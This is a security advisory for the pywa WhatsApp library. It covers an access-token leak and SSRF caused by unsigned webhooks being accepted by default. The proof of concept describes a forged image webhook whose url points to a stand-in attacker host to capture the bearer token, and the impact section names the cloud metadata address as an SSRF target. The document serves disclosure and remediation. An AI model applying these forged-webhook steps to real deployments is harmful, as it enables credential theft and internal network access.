---
title: Access token leak and SSRF via inbound media URL
summary: With no app secret set, pywa takes unsigned webhook requests, so a forged media message can send the WhatsApp access token to any URL the attacker picks.
ghsa: GHSA-fmv6-wgx6-68qj
repo: david-lev/pywa
severity: medium
cvss: CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:L/A:N
score: 6.5
cwes: [CWE-522, CWE-918]
ecosystem: pypi
packages:
  - { name: pywa, affected: '<= 4.5.0', patched: 4.6.0 }
fixes:
  - https://github.com/david-lev/pywa/commit/9dd6c3072f87ca08ea1f76fdb44e31395a4cbbdf
  - https://github.com/david-lev/pywa/commit/443f6ca4dae5fd370e36bdfac6961ceb5f6e7001
credits:
  - { login: NotAFlightRisk, role: reporter }
  - { login: david-lev, role: remediation_developer }
  - { login: david-lev, role: coordinator }
timeline:
  - { date: 2026-10-16, event: reported }
  - { date: 2026-10-18, event: triaged }
  - { date: 2026-10-26, event: patched }
  - { date: 2026-12-09, event: released, note: 4.6.0 }
  - { date: 2026-12-09, event: published }
links:
  - { label: 4.6.0 release notes, url: 'https://github.com/david-lev/pywa/releases/tag/4.6.0' }
---

## Summary

pywa's built-in webhook server skips the `X-Hub-Signature-256` check whenever no `app_secret` is set, which is the default, so an unauthenticated POST to the webhook endpoint is accepted and dispatched. For an inbound media message pywa trusts a `url` field taken straight from the request body, so when handler code downloads the media it fetches that URL with the WhatsApp Cloud API token attached and redirects followed. An attacker who can reach the webhook endpoint can forge a media message whose `url` is a host they control and collect the token, or point it at an internal address for SSRF. pywa warns when `app_secret` is absent, but only about signature validation, not that a forged request can then exfiltrate the token.

## Proof of concept

Reproduced against `pywa==4.5.0` installed from PyPI. A media-download handler is the documented primary use.

```python
from flask import Flask
from pywa import WhatsApp, filters, types

app = Flask(__name__)
wa = WhatsApp(phone_id="1122334455667", token="SENTINEL", server=app,
              verify_token="x", webhook_endpoint="/webhook")  # no app_secret

@wa.on_message(filters.image)
def on_image(_, msg: types.Message):
    msg.image.get_bytes()  # fetches msg.image.url with the bearer token

app.run(host="127.0.0.1", port=8099)
```

An inbound image's media object can carry a `url`, which `get_media_url()` returns directly for five minutes after the message timestamp, skipping the Graph API lookup. The attacker POSTs an unsigned image webhook whose image object adds `"url": "http://attacker/leak"` and a current `timestamp`; pywa then sends `GET http://attacker/leak` with header `Authorization: Bearer SENTINEL`. Setting `app_secret` makes the same POST 401, so the default-off validation is the gate.

## Impact

The leaked token is the business's WhatsApp Cloud API credential, so whoever receives it can send and read messages as the business until it's rotated. Pointing `url` at `http://169.254.169.254/` or another internal service turns the same path into SSRF. It needs the default config (no `app_secret`), handler code that downloads inbound media, and the target's `phone_number_id`, which isn't secret.

## Patches

Fixed in pywa 4.6.0: the server now refuses to start without an `app_secret` while `validate_updates` is enabled (commit 9dd6c307), and media downloads only send the access token to `https` Meta hosts (commit 443f6ca4). Upgrade with `pip install -U "pywa[server]"`.

## Workarounds

Pass `app_secret` to `WhatsApp(...)` so forged webhook requests are rejected, and rotate the access token if the endpoint was reachable without it.
